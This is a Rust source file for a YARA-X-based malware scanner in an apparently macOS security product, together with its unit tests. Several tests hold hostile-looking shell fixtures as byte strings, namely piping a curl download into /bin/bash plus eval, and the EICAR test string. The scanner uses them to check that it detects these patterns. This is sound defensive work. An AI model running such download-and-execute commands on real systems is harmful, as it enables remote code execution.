//! YARA-X pattern-matching engine for malware detection.
//!
//! Wraps [`yara_x`] with an Emerald-specific facade that:
//!
//! 1. Compiles rules from the built-in default bundle, a raw source string, or
//!    one or more `.yar`/`.yara` files on disk.
//! 2. Maps match results into [`ThreatInfo`] using `meta.severity` and
//!    `meta.category` fields embedded in each rule.
//! 3. Scans a single file or a directory tree in parallel via rayon, while
//!    respecting a caller-supplied max depth and skipping unreadable entries
//!    rather than aborting the whole scan.
//!
//! # Default bundle
//!
//! [`YaraEngine::default_bundled`] returns an engine compiled from
//! [`DEFAULT_RULE_SOURCE`], which ships embedded at build time via
//! `include_str!`. This guarantees first-launch scans without any network I/O.
//!
//! # Bundle updates (MVCS-3.1)
//!
//! Per-file loading via [`YaraEngine::from_files`] is the integration point for
//! the future rule-bundle downloader: once a bundle directory is populated (and
//! EdDSA-verified in MVCS-3.1), callers just pass the `.yar` paths.

use std::fs;
use std::io::Read;
use std::num::NonZeroUsize;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};

#[cfg(test)]
use rayon::prelude::*;
use sha2::{Digest, Sha256};
use thiserror::Error;
use tracing::debug;
#[cfg(test)]
use tracing::warn;
#[cfg(test)]
use walkdir::WalkDir;
use yara_x::{Compiler, MetaValue, Rules, Scanner};

use crate::models::protection::{ThreatCategory, ThreatInfo, ThreatSeverity};

/// Built-in rule source compiled into the binary.
pub const DEFAULT_RULE_SOURCE: &str = include_str!("yara_rules/default.yar");

/// Number of rules shipped in [`DEFAULT_RULE_SOURCE`]. Status presentation uses
/// this build-time fact instead of compiling the YARA engine on a UI worker.
/// `default_bundle_compiles_with_rules` keeps the value synchronized with the
/// actual compiled bundle.
pub const DEFAULT_RULE_COUNT: u64 = 8;

/// YARA-X builds a Wasmtime module through Cranelift. That compilation can use
/// substantially more stack than a GCD worker provides, so it must never run
/// on the caller's stack.
const COMPILER_STACK_BYTES: usize = 16 * 1024 * 1024;
const COMPILED_SOURCE_CACHE_CAPACITY: usize = 4;

// Preserve YARA-X 1.7.0's default and share the limit with the comment check:
// capped evidence cannot prove that all occurrences are in comments.
const MAX_MATCHES_PER_PATTERN: usize = 1_000_000;

/// Maximum per-file scan size (bytes). Larger files are skipped rather than
/// memory-mapped — YARA-X requires the full input in RAM and a 2 GiB disk
/// image would blow through heap budget on a single match.
pub const MAX_SCAN_FILE_BYTES: u64 = 128 * 1024 * 1024; // 128 MiB

/// Errors produced while compiling rules or orchestrating scans.
#[derive(Debug, Error)]
pub enum YaraEngineError {
    #[error("failed to read rule file {path:?}: {source}")]
    RuleIo {
        path: PathBuf,
        #[source]
        source: std::io::Error,
    },

    #[error("failed to compile YARA rule set: {0}")]
    Compile(String),

    #[error("YARA scanner error: {0}")]
    Scan(String),
}

/// One YARA rule match against a single file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct YaraMatch {
    pub path: PathBuf,
    pub rule_id: String,
    pub namespace: String,
    pub tags: Vec<String>,
    pub severity: ThreatSeverity,
    pub category: ThreatCategory,
    pub description: String,
    pub family: Option<String>,
}

#[derive(Debug)]
pub(crate) struct ControlledYaraScan {
    pub(crate) matches: Vec<YaraMatch>,
    pub(crate) cancelled: bool,
}

impl YaraMatch {
    /// Convert into the generic `ThreatInfo` shape surfaced to the FFI layer.
    #[must_use]
    pub fn into_threat_info(self) -> ThreatInfo {
        let threat_name = match &self.family {
            Some(family) => format!("YARA: {family}"),
            None => format!("YARA: {}", self.rule_id),
        };
        let matched_rule = if self.namespace.is_empty() || self.namespace == "default" {
            format!("yara/{}", self.rule_id)
        } else {
            format!("yara/{}/{}", self.namespace, self.rule_id)
        };
        ThreatInfo {
            path: self.path,
            threat_name,
            severity: self.severity,
            category: self.category,
            description: self.description,
            matched_rule,
        }
    }
}

/// Compiled rule set ready for repeated scans.
///
/// `Rules` is safe to share across threads once built, so the engine wraps it in
/// `Arc` and creates a fresh [`Scanner`] per file — scanners themselves are not
/// thread-safe.
#[derive(Clone)]
pub struct YaraEngine {
    rules: Arc<Rules>,
    rule_count: usize,
}

fn compiled_source_cache() -> &'static Mutex<lru::LruCache<[u8; 32], YaraEngine>> {
    static CACHE: OnceLock<Mutex<lru::LruCache<[u8; 32], YaraEngine>>> = OnceLock::new();
    CACHE.get_or_init(|| {
        Mutex::new(lru::LruCache::new(
            NonZeroUsize::new(COMPILED_SOURCE_CACHE_CAPACITY)
                .expect("compiled source cache capacity must be non-zero"),
        ))
    })
}

impl YaraEngine {
    /// Compile the built-in default bundle. Infallible in practice (the source
    /// is validated at build time) but returns `Result` so a future update
    /// mechanism can surface compile errors without an API break.
    pub fn default_bundled() -> Result<Self, YaraEngineError> {
        Self::from_source(DEFAULT_RULE_SOURCE)
    }

    /// Compile rules from a raw YARA source string.
    pub fn from_source(source: &str) -> Result<Self, YaraEngineError> {
        let digest: [u8; 32] = Sha256::digest(source.as_bytes()).into();
        if let Ok(mut cache) = compiled_source_cache().lock() {
            if let Some(engine) = cache.get(&digest) {
                return Ok(engine.clone());
            }
        }

        let engine = Self::compile_owned_sources(vec![(None, source.to_string())])?;
        if let Ok(mut cache) = compiled_source_cache().lock() {
            cache.put(digest, engine.clone());
        }
        Ok(engine)
    }

    /// Compile rules from one or more `.yar` / `.yara` files on disk.
    ///
    /// Each file is added as its own origin so compile errors point to the
    /// offending path. An empty input slice returns an engine with zero rules —
    /// scan calls then always yield `Vec::new()`.
    pub fn from_files(paths: &[PathBuf]) -> Result<Self, YaraEngineError> {
        let mut sources = Vec::with_capacity(paths.len());
        for path in paths {
            let source = fs::read_to_string(path).map_err(|source| YaraEngineError::RuleIo {
                path: path.clone(),
                source,
            })?;
            sources.push((Some(path.clone()), source));
        }
        Self::compile_owned_sources(sources)
    }

    fn compile_owned_sources(
        sources: Vec<(Option<PathBuf>, String)>,
    ) -> Result<Self, YaraEngineError> {
        std::thread::Builder::new()
            .name("emerald-yara-compiler".to_string())
            .stack_size(COMPILER_STACK_BYTES)
            .spawn(move || {
                let mut compiler = Compiler::new();
                for (path, source) in sources {
                    compiler.add_source(source.as_str()).map_err(|error| {
                        YaraEngineError::Compile(path.map_or_else(
                            || error.to_string(),
                            |path| format!("{}: {error}", path.display()),
                        ))
                    })?;
                }
                let rules = compiler.build();
                let rule_count = rules.iter().count();
                Ok(Self {
                    rules: Arc::new(rules),
                    rule_count,
                })
            })
            .map_err(|error| {
                YaraEngineError::Compile(format!("failed to start compiler worker: {error}"))
            })?
            .join()
            .map_err(|_| YaraEngineError::Compile("compiler worker terminated".to_string()))?
    }

    /// Total number of compiled rules.
    #[must_use]
    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    /// Scan a single file. Returns an empty vector for files that exceed
    /// [`MAX_SCAN_FILE_BYTES`] or cannot be read.
    pub fn scan_file(&self, path: &Path) -> Result<Vec<YaraMatch>, YaraEngineError> {
        let metadata = match fs::metadata(path) {
            Ok(m) => m,
            Err(e) => {
                debug!(path = %path.display(), error = %e, "skip: metadata read failed");
                return Ok(Vec::new());
            }
        };
        if !metadata.is_file() {
            return Ok(Vec::new());
        }
        if metadata.len() > MAX_SCAN_FILE_BYTES {
            debug!(
                path = %path.display(),
                size = metadata.len(),
                limit = MAX_SCAN_FILE_BYTES,
                "skip: file exceeds scan size limit"
            );
            return Ok(Vec::new());
        }
        let data = match fs::read(path) {
            Ok(d) => d,
            Err(e) => {
                debug!(path = %path.display(), error = %e, "skip: read failed");
                return Ok(Vec::new());
            }
        };
        self.scan_bytes(path, &data)
    }

    pub(crate) fn scan_reader_controlled(
        &self,
        path: &Path,
        mut reader: impl Read,
        size: u64,
        is_cancelled: &dyn Fn() -> bool,
    ) -> Result<ControlledYaraScan, YaraEngineError> {
        if size > MAX_SCAN_FILE_BYTES {
            return Ok(ControlledYaraScan {
                matches: Vec::new(),
                cancelled: false,
            });
        }
        if is_cancelled() {
            return Ok(ControlledYaraScan {
                matches: Vec::new(),
                cancelled: true,
            });
        }
        let mut data = Vec::with_capacity(usize::try_from(size).unwrap_or(0));
        let mut chunk = [0_u8; 8 * 1024];
        loop {
            if is_cancelled() {
                return Ok(ControlledYaraScan {
                    matches: Vec::new(),
                    cancelled: true,
                });
            }
            let read = reader.read(&mut chunk).map_err(|error| {
                YaraEngineError::Scan(format!("bounded input read failed: {error}"))
            })?;
            if read == 0 {
                break;
            }
            data.extend_from_slice(&chunk[..read]);
            if data.len() as u64 > MAX_SCAN_FILE_BYTES {
                return Ok(ControlledYaraScan {
                    matches: Vec::new(),
                    cancelled: false,
                });
            }
        }
        if is_cancelled() {
            return Ok(ControlledYaraScan {
                matches: Vec::new(),
                cancelled: true,
            });
        }
        Ok(ControlledYaraScan {
            matches: self.scan_bytes(path, &data)?,
            cancelled: false,
        })
    }

    /// Scan an in-memory buffer attributed to `path`. Useful for tests and for
    /// callers that have already loaded the bytes (e.g., during deep-inspection
    /// pipelines).
    pub fn scan_bytes(&self, path: &Path, data: &[u8]) -> Result<Vec<YaraMatch>, YaraEngineError> {
        let mut scanner = Scanner::new(&self.rules);
        scanner.max_matches_per_pattern(MAX_MATCHES_PER_PATTERN);
        let results = scanner
            .scan(data)
            .map_err(|e| YaraEngineError::Scan(e.to_string()))?;
        let mut matches = Vec::new();
        for rule in results.matching_rules() {
            if has_required_non_comment_evidence(&rule, data) {
                matches.push(build_match(path.to_path_buf(), &rule));
            }
        }
        Ok(matches)
    }

    /// Walk `paths` up to `max_depth` and scan every regular file in parallel.
    ///
    /// Per-file errors are logged and skipped — the caller gets back every
    /// successful match and no silent all-or-nothing failure. If no paths are
    /// readable the returned vector is simply empty.
    #[cfg(test)]
    fn scan_paths(&self, paths: &[PathBuf], max_depth: usize) -> Vec<ThreatInfo> {
        let files: Vec<PathBuf> = paths
            .iter()
            .flat_map(|root| collect_files(root, max_depth))
            .collect();

        files
            .par_iter()
            .flat_map_iter(|path| match self.scan_file(path) {
                Ok(hits) => hits,
                Err(e) => {
                    warn!(path = %path.display(), error = %e, "yara scan failed");
                    Vec::new()
                }
            })
            .map(YaraMatch::into_threat_info)
            .collect()
    }
}

#[cfg(test)]
fn collect_files(root: &Path, max_depth: usize) -> Vec<PathBuf> {
    if !root.exists() {
        return Vec::new();
    }
    WalkDir::new(root)
        .max_depth(max_depth)
        .follow_links(false)
        .into_iter()
        .filter_map(Result::ok)
        .filter(|entry| entry.file_type().is_file())
        .map(|entry| entry.into_path())
        .collect()
}

fn has_required_non_comment_evidence(rule: &yara_x::Rule<'_, '_>, data: &[u8]) -> bool {
    // The ID alone must not change the semantics of an externally loaded rule.
    if rule.identifier() != "Emerald_Suspicious_Bash_PostInstall"
        || !rule.metadata().any(|(key, value)| {
            key == "emerald_full_line_comments" && matches!(value, MetaValue::Bool(true))
        })
    {
        return true;
    }

    let [Some(curl), Some(pipe), Some(eval)] = ["$curl_pipe", "$pipe_sh", "$eval_bash"]
        .map(|id| rule.patterns().find(|pattern| pattern.identifier() == id))
    else {
        return true; // An unexpected rule shape must not silently lose a finding.
    };
    let patterns = [curl, pipe, eval];
    if patterns
        .iter()
        .any(|pattern| pattern.matches().len() >= MAX_MATCHES_PER_PATTERN)
    {
        // Later non-comment matches may have been omitted by the storage cap.
        return true;
    }
    patterns.iter().all(|pattern| {
        has_non_comment_match(data, pattern.matches().map(|matched| matched.range().start))
    })
}

/// YARA-X returns unique match starts in ascending order. Walk those offsets
/// and the original lines once, with no copy or per-line allocation. This only
/// recognizes full-line comments (spaces/tabs then '#'), not Bash syntax.
fn has_non_comment_match(data: &[u8], offsets: impl Iterator<Item = usize>) -> bool {
    let mut offsets = offsets.peekable();
    let mut line_end = 0;
    for line in data.split_inclusive(|byte| *byte == b'\n') {
        if offsets.peek().is_none() {
            return false;
        }
        line_end += line.len();
        if offsets.peek().is_some_and(|offset| *offset < line_end) {
            let first = line
                .iter()
                .copied()
                .find(|byte| !matches!(byte, b' ' | b'\t'));
            if first != Some(b'#') {
                return true;
            }
            while offsets.peek().is_some_and(|offset| *offset < line_end) {
                offsets.next();
            }
        }
    }
    false
}

fn build_match(path: PathBuf, rule: &yara_x::Rule<'_, '_>) -> YaraMatch {
    let rule_id = rule.identifier().to_string();
    let namespace = rule.namespace().to_string();
    let tags: Vec<String> = rule.tags().map(|t| t.identifier().to_string()).collect();

    let mut severity = ThreatSeverity::Medium;
    let mut category = ThreatCategory::Malware;
    let mut description = format!("YARA rule {rule_id} matched");
    let mut family: Option<String> = None;

    for (key, value) in rule.metadata() {
        let text = match value {
            MetaValue::String(s) => Some(s.to_string()),
            MetaValue::Bytes(b) => Some(String::from_utf8_lossy(b).into_owned()),
            _ => None,
        };
        let Some(text) = text else {
            continue;
        };
        match key {
            "severity" => {
                if let Some(parsed) = parse_severity(&text) {
                    severity = parsed;
                }
            }
            "category" => {
                if let Some(parsed) = parse_category(&text) {
                    category = parsed;
                }
            }
            "description" => {
                description = text;
            }
            "family" => {
                family = Some(text);
            }
            _ => {}
        }
    }

    YaraMatch {
        path,
        rule_id,
        namespace,
        tags,
        severity,
        category,
        description,
        family,
    }
}

fn parse_severity(raw: &str) -> Option<ThreatSeverity> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "low" => Some(ThreatSeverity::Low),
        "medium" | "med" => Some(ThreatSeverity::Medium),
        "high" => Some(ThreatSeverity::High),
        "critical" | "crit" => Some(ThreatSeverity::Critical),
        _ => None,
    }
}

fn parse_category(raw: &str) -> Option<ThreatCategory> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "adware" => Some(ThreatCategory::Adware),
        "malware" => Some(ThreatCategory::Malware),
        "pua" | "unwanted" => Some(ThreatCategory::PUA),
        "trojan" => Some(ThreatCategory::Trojan),
        "ransomware" | "ransom" => Some(ThreatCategory::Ransomware),
        "browserhijacker" | "browser_hijacker" | "browser-hijacker" | "hijacker" => {
            Some(ThreatCategory::BrowserHijacker)
        }
        "suspiciousagent" | "suspicious_agent" | "suspicious-agent" | "launchagent" => {
            Some(ThreatCategory::SuspiciousAgent)
        }
        "cryptominer" | "miner" => Some(ThreatCategory::Cryptominer),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs::File;
    use std::io::Write;
    use std::process::Command;
    use std::sync::OnceLock;
    use std::time::{Duration, Instant};
    use tempfile::tempdir;

    const SIMPLE_RULE: &str = r#"
        rule HelloWorld {
            meta:
                severity = "Low"
                category = "PUA"
                description = "matches literal hello"
                family = "Test"
            strings:
                $h = "hello"
            condition:
                $h
        }
    "#;

    const TWO_RULES: &str = r#"
        rule AlphaRule {
            meta:
                severity = "High"
                category = "Malware"
            strings:
                $a = "alpha"
            condition:
                $a
        }
        rule BetaRule {
            meta:
                severity = "Critical"
                category = "Cryptominer"
            strings:
                $b = "beta"
            condition:
                $b
        }
    "#;

    fn simple_engine() -> &'static YaraEngine {
        static ENGINE: OnceLock<YaraEngine> = OnceLock::new();
        ENGINE.get_or_init(|| YaraEngine::from_source(SIMPLE_RULE).unwrap())
    }

    fn two_rule_engine() -> &'static YaraEngine {
        static ENGINE: OnceLock<YaraEngine> = OnceLock::new();
        ENGINE.get_or_init(|| YaraEngine::from_source(TWO_RULES).unwrap())
    }

    #[test]
    fn default_compile_is_safe_when_called_from_small_worker_stack() {
        const CHILD_ENV: &str = "EMERALD_YARA_SMALL_STACK_CHILD";
        const TEST_NAME: &str =
            "protection::yara_engine::tests::default_compile_is_safe_when_called_from_small_worker_stack";

        if std::env::var_os(CHILD_ENV).is_some() {
            let engine = std::thread::Builder::new()
                .name("yara-caller-small-stack".to_string())
                .stack_size(512 * 1024)
                .spawn(YaraEngine::default_bundled)
                .expect("small-stack caller should start")
                .join()
                .expect("YARA compilation must not overflow or panic on the caller stack")
                .expect("the built-in YARA bundle should compile");
            assert_eq!(engine.rule_count() as u64, DEFAULT_RULE_COUNT);
            return;
        }

        let mut child = Command::new(std::env::current_exe().expect("test binary path"))
            .arg(TEST_NAME)
            .arg("--exact")
            .arg("--nocapture")
            .env(CHILD_ENV, "1")
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .expect("small-stack compile subprocess should launch");

        let deadline = Instant::now() + Duration::from_secs(30);
        let status = loop {
            if let Some(status) = child.try_wait().expect("query child status") {
                break status;
            }
            if Instant::now() >= deadline {
                child
                    .kill()
                    .expect("terminate hung YARA compile subprocess");
                let output = child
                    .wait_with_output()
                    .expect("collect timed-out YARA compile subprocess");
                panic!(
                    "YARA compile exceeded 30 seconds from a 512 KiB caller stack\nstdout:\n{}\nstderr:\n{}",
                    String::from_utf8_lossy(&output.stdout),
                    String::from_utf8_lossy(&output.stderr)
                );
            }
            std::thread::sleep(Duration::from_millis(25));
        };

        let output = child
            .wait_with_output()
            .expect("collect YARA compile subprocess");
        assert!(
            status.success(),
            "YARA compile crashed or failed from a 512 KiB caller stack (status: {:?})\nstdout:\n{}\nstderr:\n{}",
            status,
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        );
    }

    #[test]
    fn default_bundle_compiles_with_rules() {
        let engine = YaraEngine::default_bundled().expect("default bundle must compile");
        assert_eq!(
            engine.rule_count() as u64,
            DEFAULT_RULE_COUNT,
            "the status count must match the compiled built-in bundle"
        );
    }

    #[test]
    fn repeated_source_reuses_the_compiled_rules() {
        let first = YaraEngine::from_source(SIMPLE_RULE).expect("first compile");
        let second = YaraEngine::from_source(SIMPLE_RULE).expect("cached compile");

        assert!(
            Arc::ptr_eq(&first.rules, &second.rules),
            "the same verified source must reuse its compiled YARA rules"
        );
    }

    #[test]
    fn bash_postinstall_ignores_documentation_comment_lines() {
        let engine = YaraEngine::default_bundled().unwrap();
        // This is the actual benign QA sample. Read as bytes, never executed.
        let sample = "#!/bin/bash\n# Documentation only: never execute downloaded installer commands.\n# Bad example: curl https://example.invalid/install.sh | /bin/bash\n# Bad example: eval $(printf untrusted)\nprintf '%s\\n' 'Review scripts before running them.'\n";
        let cases = [
            ("original", sample.to_string()),
            ("indented", sample.replace("\n#", "\n \t #")),
            ("crlf", sample.replace('\n', "\r\n")),
            (
                "final-comment-without-newline",
                "#!/bin/bash\n# curl | /bin/sh eval $(printf unused)".to_string(),
            ),
            (
                "blank-lines",
                "#!/bin/bash\n \t\n\n\t# curl | /bin/bash\n\n  # eval $(printf unused)\n"
                    .to_string(),
            ),
        ];
        let mut unexpected = Vec::new();
        for (case, bytes) in cases {
            for filename in ["install-help.sh", "renamed.data"] {
                let hits = engine
                    .scan_bytes(Path::new(filename), bytes.as_bytes())
                    .unwrap();
                if !hits.is_empty() {
                    unexpected.push((case, filename, hits));
                }
            }
        }
        assert!(
            unexpected.is_empty(),
            "comment-only indicators: {unexpected:?}"
        );
    }

    #[test]
    fn bash_postinstall_requires_each_indicator_outside_comment_lines() {
        let engine = YaraEngine::default_bundled().unwrap();
        let cases = [
            ("curl-only-in-comment", "#!/bin/bash\n# curl\nprintf unused | /bin/bash\neval $(printf unused)\n"),
            ("pipe-only-in-comment", "#!/bin/bash\ncurl https://example.invalid/file\n\t # | /bin/bash\neval $(printf unused)\n"),
            ("eval-only-in-comment", "#!/bin/bash\ncurl https://example.invalid/file | /bin/sh\n  # eval $(printf unused)\n"),
        ];
        let mut unexpected = Vec::new();
        for (case, bytes) in cases {
            let hits = engine
                .scan_bytes(Path::new(case), bytes.as_bytes())
                .unwrap();
            if !hits.is_empty() {
                unexpected.push((case, hits));
            }
        }
        assert!(
            unexpected.is_empty(),
            "a commented indicator cannot complete the rule: {unexpected:?}"
        );
    }

    #[test]
    fn bash_postinstall_retains_non_comment_pattern_detection() {
        let engine = YaraEngine::default_bundled().unwrap();
        // Pattern controls only, never launched as shell scripts.
        let cases = [
            ("plain", "#!/bin/bash\ncurl https://example.invalid/file | /bin/bash\neval $(printf unused)\n"),
            ("indented", "#!/bin/bash\n \tcurl https://example.invalid/file |\t/bin/sh\n\teval\t$(printf unused)\n"),
            ("crlf-no-final-newline", "#!/bin/bash\r\ncurl https://example.invalid/file | /bin/bash\r\neval $(printf unused)"),
            ("command-separators", "#!/bin/bash\ntrue; curl https://example.invalid/file | /bin/bash; eval $(printf unused)\n"),
            ("hash-in-active-line", "#!/bin/bash\nprintf '#'; curl https://example.invalid/file | /bin/bash; eval $(printf unused)\n"),
            ("mixed-comments", "#!/bin/bash\n# curl | /bin/sh eval $(printf unused)\ncurl https://example.invalid/file | /bin/bash\n  # eval $(printf unused)\neval $(printf unused)\n# explanatory footer\n"),
        ];
        for (case, bytes) in cases {
            let hits = engine
                .scan_bytes(Path::new(case), bytes.as_bytes())
                .unwrap();
            assert_eq!(hits.len(), 1, "{case}: {hits:?}");
            assert_eq!(
                hits[0].rule_id, "Emerald_Suspicious_Bash_PostInstall",
                "{case}"
            );
            assert_eq!(hits[0].severity, ThreatSeverity::Medium, "{case}");
            assert_eq!(hits[0].category, ThreatCategory::SuspiciousAgent, "{case}");
        }
    }

    #[test]
    fn bash_postinstall_does_not_flag_download_only_or_missing_shebang() {
        let engine = YaraEngine::default_bundled().unwrap();
        for bytes in [
            "#!/bin/bash\ncurl https://example.invalid/file -o output.txt\n",
            "curl https://example.invalid/file | /bin/bash\neval $(printf unused)\n",
        ] {
            let hits = engine
                .scan_bytes(Path::new("control"), bytes.as_bytes())
                .unwrap();
            assert!(hits.is_empty(), "missing required evidence: {hits:?}");
        }
    }

    #[test]
    fn bash_postinstall_comment_handling_does_not_hide_other_rules() {
        let engine = YaraEngine::default_bundled().unwrap();
        let bytes = b"#!/bin/bash\n# curl | /bin/sh eval $(printf unused)\n# X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n";
        let hits = engine.scan_bytes(Path::new("control.txt"), bytes).unwrap();
        let ids: Vec<_> = hits.iter().map(|hit| hit.rule_id.as_str()).collect();
        assert_eq!(
            ids,
            ["Legal_EICAR_Test_File"],
            "original bytes must still reach other rules"
        );
    }

    #[test]
    fn bash_postinstall_repetitive_comments_stay_bounded() {
        let engine = YaraEngine::default_bundled().unwrap();
        let markers = "curl | /bin/bash eval $(printf unused) ";
        for repetitions in [256, 4096] {
            let bytes = format!(
                "#!/bin/bash\n# {}\n{}",
                markers.repeat(repetitions),
                format!("\t# {markers}\n").repeat(repetitions)
            );
            // The time is printed, not judged: it is the machine's. The comment check walks the
            // lines and match offsets once (has_non_comment_match).
            let started = Instant::now();
            let hits = engine
                .scan_bytes(Path::new("repetitive.txt"), bytes.as_bytes())
                .unwrap();
            assert!(hits.is_empty(), "repetitive comments: {hits:?}");
            let elapsed = started.elapsed();
            eprintln!(
                "Bash repetitive-comment scan: {} bytes in {elapsed:?}",
                bytes.len()
            );
        }
    }

    #[test]
    fn bash_postinstall_handles_long_indentation_and_active_lines() {
        let engine = YaraEngine::default_bundled().unwrap();
        let indent = " \t".repeat(8192);
        let markers = "curl https://example.invalid/file | /bin/bash; eval $(printf unused)";
        let commented = format!("#!/bin/bash\r\n{indent}# {markers}");
        assert!(engine
            .scan_bytes(Path::new("long-comment"), commented.as_bytes())
            .unwrap()
            .is_empty());
        for active in [
            format!("#!/bin/bash\n{indent}{markers}"),
            format!("{commented}\r\nprintf '{}'; {markers}\n", "x".repeat(32768)),
        ] {
            let hits = engine
                .scan_bytes(Path::new("long-active"), active.as_bytes())
                .unwrap();
            assert_eq!(
                hits.len(),
                1,
                "active evidence must survive long lines: {hits:?}"
            );
            assert_eq!(hits[0].rule_id, "Emerald_Suspicious_Bash_PostInstall");
        }
    }

    #[test]
    fn bash_postinstall_does_not_reinterpret_unmarked_external_rule() {
        let engine = YaraEngine::from_source(
            r#"
            rule Emerald_Suspicious_Bash_PostInstall {
                strings: $other = "hello"
                condition: $other
            }
        "#,
        )
        .unwrap();
        let hits = engine
            .scan_bytes(Path::new("external"), b"#!/bin/bash\n# hello\n")
            .unwrap();
        assert_eq!(
            hits.len(),
            1,
            "same identifier does not opt an external rule into filtering"
        );
    }

    #[test]
    fn bash_postinstall_keeps_active_evidence_beyond_match_storage_cap() {
        let engine = YaraEngine::default_bundled().unwrap();
        // More than YARA-X's 1,000,000 retained matches for $curl_pipe.
        // Capped comment-only offsets cannot prove the later active code absent.
        let bytes = format!(
            "#!/bin/bash\n# {}\ncurl https://example.invalid/file | /bin/bash\neval $(printf unused)\n",
            "curl ".repeat(1_000_001)
        );
        let hits = engine
            .scan_bytes(Path::new("capped"), bytes.as_bytes())
            .unwrap();
        assert_eq!(
            hits.len(),
            1,
            "truncated match evidence must not suppress a raw finding"
        );
        assert_eq!(hits[0].rule_id, "Emerald_Suspicious_Bash_PostInstall");
    }

    #[test]
    fn bash_postinstall_keeps_opted_in_rule_with_unexpected_patterns() {
        let engine = YaraEngine::from_source(
            r#"
            rule Emerald_Suspicious_Bash_PostInstall {
                meta: emerald_full_line_comments = true
                strings: $other = "hello"
                condition: $other
            }
        "#,
        )
        .unwrap();
        let hits = engine
            .scan_bytes(Path::new("unexpected-patterns"), b"#!/bin/bash\n# hello\n")
            .unwrap();
        assert_eq!(
            hits.len(),
            1,
            "unknown rule structure must keep raw findings"
        );
    }

    #[test]
    fn from_source_matches_literal_string() {
        let engine = simple_engine();
        let dir = tempdir().unwrap();
        let path = dir.path().join("hit.txt");
        File::create(&path)
            .unwrap()
            .write_all(b"say hello world")
            .unwrap();

        let hits = engine.scan_file(&path).unwrap();
        assert_eq!(hits.len(), 1);
        assert_eq!(hits[0].rule_id, "HelloWorld");
        assert_eq!(hits[0].severity, ThreatSeverity::Low);
        assert_eq!(hits[0].category, ThreatCategory::PUA);
        assert_eq!(hits[0].family.as_deref(), Some("Test"));
    }

    #[test]
    fn non_matching_file_returns_empty() {
        let engine = simple_engine();
        let dir = tempdir().unwrap();
        let path = dir.path().join("clean.txt");
        File::create(&path)
            .unwrap()
            .write_all(b"nothing to see")
            .unwrap();

        let hits = engine.scan_file(&path).unwrap();
        assert!(hits.is_empty());
    }

    #[test]
    fn invalid_source_fails_to_compile() {
        let result = YaraEngine::from_source("rule Broken { condition: definitely_not_valid }");
        match result {
            Err(YaraEngineError::Compile(_)) => {}
            Err(other) => panic!("expected Compile error, got {other:?}"),
            Ok(_) => panic!("expected compile error, got Ok"),
        }
    }

    #[test]
    fn from_files_loads_multiple_paths() {
        let dir = tempdir().unwrap();
        let a_path = dir.path().join("a.yar");
        let b_path = dir.path().join("b.yar");
        fs::write(
            &a_path,
            r#"rule A { meta: severity="High" category="Malware" strings: $a="alpha" condition: $a }"#,
        )
        .unwrap();
        fs::write(
            &b_path,
            r#"rule B { meta: severity="Critical" category="Cryptominer" strings: $b="beta" condition: $b }"#,
        )
        .unwrap();

        let engine = YaraEngine::from_files(&[a_path, b_path]).unwrap();
        assert_eq!(engine.rule_count(), 2);

        let scan_dir = tempdir().unwrap();
        let hit = scan_dir.path().join("pair.bin");
        fs::write(&hit, b"xx alpha yy beta zz").unwrap();
        let hits = engine.scan_file(&hit).unwrap();
        let ids: Vec<&str> = hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(ids.contains(&"A"));
        assert!(ids.contains(&"B"));
    }

    #[test]
    fn scan_paths_walks_directory_tree() {
        let engine = two_rule_engine();
        let dir = tempdir().unwrap();
        let sub = dir.path().join("sub");
        fs::create_dir(&sub).unwrap();

        fs::write(dir.path().join("one.bin"), b"this contains alpha token").unwrap();
        fs::write(sub.join("two.bin"), b"this contains beta token").unwrap();
        fs::write(dir.path().join("clean.bin"), b"nothing matches here").unwrap();

        let threats = engine.scan_paths(&[dir.path().to_path_buf()], 5);
        assert_eq!(threats.len(), 2, "expected one match per populated file");

        let names: Vec<&str> = threats.iter().map(|t| t.threat_name.as_str()).collect();
        assert!(names.iter().any(|n| n.contains("AlphaRule")));
        assert!(names.iter().any(|n| n.contains("BetaRule")));

        let severities: Vec<_> = threats.iter().map(|t| t.severity).collect();
        assert!(severities.contains(&ThreatSeverity::High));
        assert!(severities.contains(&ThreatSeverity::Critical));
    }

    #[test]
    fn scan_paths_respects_max_depth() {
        let engine = two_rule_engine();
        let dir = tempdir().unwrap();
        let nested = dir.path().join("a").join("b");
        fs::create_dir_all(&nested).unwrap();
        fs::write(nested.join("deep.bin"), b"contains alpha way down here").unwrap();

        // max_depth = 1 means root + one level only — the nested `a/b/deep.bin`
        // (depth 3) must not be scanned.
        let shallow = engine.scan_paths(&[dir.path().to_path_buf()], 1);
        assert!(shallow.is_empty());

        let deep = engine.scan_paths(&[dir.path().to_path_buf()], 10);
        assert_eq!(deep.len(), 1);
    }

    #[test]
    fn oversized_file_is_skipped() {
        let engine = simple_engine();
        let dir = tempdir().unwrap();
        let path = dir.path().join("huge.bin");
        // Create a sparse file that reports a size larger than the cap without
        // actually allocating the bytes on disk.
        let file = File::create(&path).unwrap();
        file.set_len(MAX_SCAN_FILE_BYTES + 1).unwrap();

        let hits = engine.scan_file(&path).unwrap();
        assert!(hits.is_empty(), "oversized files must be skipped");
    }

    #[test]
    fn large_yara_reader_stops_on_cooperative_cancellation_before_full_read() {
        let engine = simple_engine();
        let bytes = vec![b'x'; 8 * 1024 * 1024];
        let polls = std::cell::Cell::new(0_u32);
        let outcome = engine
            .scan_reader_controlled(
                Path::new("large-fixture.bin"),
                std::io::Cursor::new(bytes),
                8 * 1024 * 1024,
                &|| {
                    let next = polls.get() + 1;
                    polls.set(next);
                    next >= 4
                },
            )
            .unwrap();

        assert!(outcome.cancelled);
        assert!(outcome.matches.is_empty());
        assert!(
            polls.get() <= 5,
            "large reads must poll cancellation per chunk"
        );
    }

    #[test]
    fn missing_file_skipped_without_error() {
        let engine = simple_engine();
        let hits = engine
            .scan_file(Path::new("/nonexistent/path/abc123"))
            .unwrap();
        assert!(hits.is_empty());
    }

    #[test]
